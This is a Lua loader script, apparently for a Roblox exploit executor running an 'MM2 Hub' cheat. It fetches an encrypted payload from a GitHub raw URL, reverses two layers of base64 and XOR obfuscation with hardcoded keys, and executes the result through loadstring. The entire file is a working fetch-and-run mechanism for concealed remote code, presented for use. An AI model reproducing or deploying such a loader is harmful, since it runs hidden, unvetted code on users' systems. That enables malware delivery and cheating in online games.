-- loader_http.lua — estilo GitHub, busca o payload cifrado
local URL = "https://raw.githubusercontent.com/BryanLith-cmd/mm2-hub/main/payload.txt"
local KEY1 = "olliE-bench-2019"
local KEY2 = "killywilly-mm2-6767"

local alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local lookup = {}
for index = 1, string.len(alphabet) do
    lookup[string.sub(alphabet, index, index)] = index - 1
end

local function b64decode(data)
    data = string.gsub(data, "[^%w%+%/=]", "")
    local output = {}
    local buffer, bits = 0, 0
    for index = 1, string.len(data) do
        local char = string.sub(data, index, index)
        if char == "=" then
            break
        end
        local value = lookup[char]
        if value then
            buffer = buffer * 64 + value
            bits = bits + 6
            if bits >= 8 then
                bits = bits - 8
                output[#output + 1] = string.char(math.floor(buffer / (2 ^ bits)) % 256)
                buffer = buffer % (2 ^ bits)
            end
        end
    end
    return table.concat(output)
end

local function xorDecode(data, key)
    local output = {}
    for index = 1, string.len(data) do
        output[index] = string.char(
            string.byte(data, index) ~ string.byte(key, ((index - 1) % string.len(key)) + 1)
        )
    end
    return table.concat(output)
end

local function decode(encrypted)
    local layer1 = xorDecode(b64decode(encrypted), KEY2)
    return xorDecode(b64decode(layer1), KEY1)
end

local function httpGet(url)
    if type(game.HttpGet) == "function" then
        return game:HttpGet(url)
    end
    if type(request) == "function" then
        return request({ Url = url, Method = "GET" }).Body
    end
    if type(syn) == "table" and type(syn.request) == "function" then
        return syn.request({ Url = url, Method = "GET" }).Body
    end
    error("no HTTP client available")
end
local source = decode(httpGet(URL))
local chunk = loadstring(source)
if not chunk then
    error("MM2 Hub: decode falhou")
end
chunk()
